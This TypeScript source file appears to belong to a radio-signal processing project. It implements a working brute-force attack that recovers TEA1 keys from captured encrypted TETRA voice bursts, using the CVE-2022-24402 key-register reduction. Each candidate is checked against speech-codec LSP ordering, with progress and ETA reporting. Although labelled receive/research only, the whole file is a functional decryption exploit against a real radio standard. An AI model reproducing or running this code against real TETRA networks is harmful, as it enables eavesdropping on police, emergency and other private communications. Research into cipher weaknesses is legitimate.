/**
 * TEA1 brute-force key recovery, receive/research only. No DOM.
 *
 * TEA1's 80-bit key collapses to a 32-bit key register (CVE-2022-24402), making exhaustive search over 2^32
 * candidates feasible. This module tries every register value against a captured encrypted TETRA voice burst,
 * validating each candidate by decrypting the two speech frames and checking the ACELP LSP codebook values
 * for the ordering property (ascending in frequency = descending in cosine domain).
 *
 * At ~200K candidates/sec in JS the full search takes ~6 hours single-threaded. The cracker runs in the DSP
 * worker, yielding between chunks so real-time processing is not blocked. A found key is reported immediately.
 */
import { tea1ExpandIv, tea1Inner, tetraBuildIv, type TetraFrameNumbers } from './tea1.js';
import { TETRA_SPEECH_ORDER, tetraLsp } from './dsp/fleet/tetra-acelp.js';

/** The c2 bit positions (even indices only, for frame A) that carry the 26 LSP bits (B1-B26). */
const LSP_C2: number[] = (() => {
  const inv = new Int16Array(138).fill(-1);
  for (let j = 0; j < TETRA_SPEECH_ORDER.length; j++) inv[TETRA_SPEECH_ORDER[j]] = j;
  const out: number[] = [];
  for (let b = 1; b <= 26; b++) out.push(2 * inv[b]);
  return out;
})();
const LSP_BYTES = LSP_C2.map(i => i >> 3);
const LSP_SHIFTS = LSP_C2.map(i => 7 - (i & 7));

function lspValid(ks: Uint8Array, c2: Uint8Array): boolean {
  let bits = 0;
  for (let i = 0; i < 26; i++) {
    const ci = LSP_C2[i];
    const plain = ((c2[ci] & 1) ^ ((ks[LSP_BYTES[i]] >> LSP_SHIFTS[i]) & 1)) & 1;
    bits = (bits << 1) | plain;
  }
  const i1 = (bits >> 18) & 0xff, i2 = (bits >> 9) & 0x1ff, i3 = bits & 0x1ff;
  const q = tetraLsp(i1, i2, i3);
  for (let k = 1; k < 10; k++) if (q[k] >= q[k - 1]) return false;
  return true;
}

export interface Tea1CrackState {
  c2: Uint8Array;
  ivHi: number;
  ivLo: number;
  next: number;
  found: number;
  startMs: number;
}

export function tea1CrackInit(c2: Uint8Array, fn: TetraFrameNumbers): Tea1CrackState {
  const [ivHi, ivLo] = tea1ExpandIv(tetraBuildIv(fn));
  return { c2: c2.slice(0, 274), ivHi, ivLo, next: 0, found: -1, startMs: performance.now() };
}

/**
 * Run one chunk of the brute-force search. Returns true if the key was found or the space is exhausted.
 * [ms] is the time budget for this chunk (default 20ms to stay responsive).
 */
export function tea1CrackStep(st: Tea1CrackState, ms = 20): boolean {
  if (st.found >= 0) return true;
  const t0 = performance.now();
  const ks = new Uint8Array(32);
  const { c2, ivHi, ivLo } = st;
  let kr = st.next;
  while (kr <= 0xffffffff) {
    tea1Inner(ivHi, ivLo, kr >>> 0, 32, ks);
    if (lspValid(ks, c2)) {
      st.found = kr >>> 0;
      st.next = kr + 1;
      return true;
    }
    kr++;
    if ((kr & 0xfff) === 0 && performance.now() - t0 >= ms) break;
  }
  st.next = kr;
  return kr > 0xffffffff;
}

export function tea1CrackProgress(st: Tea1CrackState): { pct: number; keysPerSec: number; etaSec: number } {
  const elapsed = (performance.now() - st.startMs) / 1000;
  const done = st.next;
  const total = 0x100000000;
  const pct = done / total * 100;
  const kps = elapsed > 0 ? done / elapsed : 0;
  const remaining = total - done;
  const eta = kps > 0 ? remaining / kps : Infinity;
  return { pct, keysPerSec: kps, etaSec: eta };
}
